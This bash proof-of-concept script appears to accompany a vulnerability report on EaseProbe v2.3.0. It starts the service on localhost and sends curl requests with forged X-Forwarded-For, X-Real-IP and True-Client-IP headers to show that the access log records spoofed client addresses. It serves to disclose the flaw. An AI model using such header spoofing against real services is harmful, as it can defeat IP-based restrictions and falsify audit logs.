#!/bin/bash
# EaseProbe chi RealIP IP Spoofing PoC
# Target: easeprobe v2.3.0 (chi/v5@v5.2.1)

set -e

cd "$(dirname "$0")"

echo "=========================================="
echo "EaseProbe RealIP IP Spoofing PoC"
echo "=========================================="

# 1. 写配置
cat > poc_config.yaml <<'EOF'
http:
  - name: dummy
    url: http://127.0.0.1:12345
    interval: 1h

notify:
  log:
    - name: console
      file: "-"

settings:
  http:
    ip: 0.0.0.0
    port: 8181
    log:
      file: "-"
      self_rotate: false
EOF

echo "[+] Config written: poc_config.yaml"

# 2. 后台启动 easeprobe
nohup ./easeprobe -d -f poc_config.yaml > /tmp/easeprobe_poc.log 2>&1 &
PID=$!
echo "[+] easeprobe started, PID: $PID"
sleep 3

# 3. 测试
echo ""
echo "=== Step 1: 正常请求 ==="
curl -s http://localhost:8181/ > /dev/null
echo "curl http://localhost:8181/"

echo ""
echo "=== Step 2: 伪造 X-Forwarded-For ==="
curl -s -H "X-Forwarded-For: 127.0.0.1" http://localhost:8181/ > /dev/null
echo "curl -H 'X-Forwarded-For: 127.0.0.1' http://localhost:8181/"

echo ""
echo "=== Step 3: 伪造 X-Real-IP ==="
curl -s -H "X-Real-IP: 10.0.0.1" http://localhost:8181/ > /dev/null
echo "curl -H 'X-Real-IP: 10.0.0.1' http://localhost:8181/"

echo ""
echo "=== Step 4: 伪造 True-Client-IP ==="
curl -s -H "True-Client-IP: 192.168.1.100" http://localhost:8181/ > /dev/null
echo "curl -H 'True-Client-IP: 192.168.1.100' http://localhost:8181/"

# 4. 等待日志刷新
sleep 1

# 5. 查看 Access Log
echo ""
echo "=========================================="
echo "Access Log 结果（最近 10 行）"
echo "=========================================="
grep "from" /tmp/easeprobe_poc.log | tail -10 || true

# 6. 清理
echo ""
echo "[+] Cleaning up..."
kill $PID 2>/dev/null || true
rm -f /tmp/easeprobe_poc.log poc_config.yaml
echo "[+] PoC finished."
